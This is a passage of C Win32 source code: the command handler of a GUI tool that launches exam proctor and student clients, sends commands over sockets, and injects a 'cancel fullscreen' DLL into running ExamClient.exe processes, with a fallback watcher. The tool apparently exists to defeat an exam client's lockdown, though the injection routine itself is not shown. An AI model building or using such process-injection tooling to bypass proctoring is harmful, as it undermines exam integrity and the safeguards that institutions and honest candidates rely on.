                student_send_cmd(cmd);
                SetWindowTextA(g2_cmd, "");
            }
            return 0;
        }

        /* ---- 本地部署 ---- */
        case ID3_SRV_DIR:
            if (pick_root()) {
                SetWindowTextA(g3_srvpath, g_serverRoot);
                g3log("[*] 已选择监考端目录");
            }
            return 0;
        case ID3_SRV_START:
            CreateThread(NULL, 0, start_server_thread, NULL, 0, NULL);
            return 0;
        case ID3_SRV_STOP:
            CreateThread(NULL, 0, stop_server_thread, NULL, 0, NULL);
            g3log("[*] 已请求停止监考端");
            return 0;
        case ID3_CLI_DIR:
            if (pick_client_root()) {
                SetWindowTextA(g3_clipath, g_clientRoot);
                g3log("[*] 已选择考生端目录");
            } else {
                g3log("[!] 目录无效（需包含 bin\\ExamClient.exe）");
            }
            return 0;
        case ID3_CLI_START:
            CreateThread(NULL, 0, start_clients_thread, NULL, 0, NULL);
            return 0;
        case ID3_CLI_STOP:
            CreateThread(NULL, 0, stop_client_thread, NULL, 0, NULL);
            return 0;
        case ID3_QUICK:
            CreateThread(NULL, 0, quick_launch_thread, NULL, 0, NULL);
            return 0;
        case ID3_EXPORT:
            export_logs_dialog();
            return 0;
        case ID3_NOFS:
            if (SendMessageA(g3_nofs, BM_GETCHECK, 0, 0) == BST_CHECKED) {
                int n = inject_nofs_running();
                if (n > 0) {
                    char m[96];
                    snprintf(m, sizeof(m), "[*] 已向 %d 个考生端进程注入取消全屏 DLL", n);
                    g3log(m);
                } else if (find_process("ExamClient.exe")) {
                    start_nofs_watch();
                    g3log("[!] DLL 注入失败，已启用外部兜底");
                } else {
                    g3log("[*] 已启用：下次启动考生端时注入取消全屏 DLL");
                }
            } else {
                g_nofsOn = 0;
                g3log("[*] 已关闭全屏取消（已注入的进程需重启考生端恢复）");
            }
            return 0;
        }
        return 0;

    case WM_DESTROY:
        if (g_origLocal) free(g_origLocal);
        if (g_origRemote) free(g_origRemote);
        if (g_shell != INVALID_SOCKET) closesocket(g_shell);
        if (g_student != INVALID_SOCKET) closesocket(g_student);
        free(g_page[0]); free(g_page[1]); free(g_page[2]);
        DeleteCriticalSection(&g_capLock);
        WSACleanup();
        PostQuitMessage(0);
        return 0;
    }
    return DefWindowProcA(hwnd, msg, wp, lp);
}
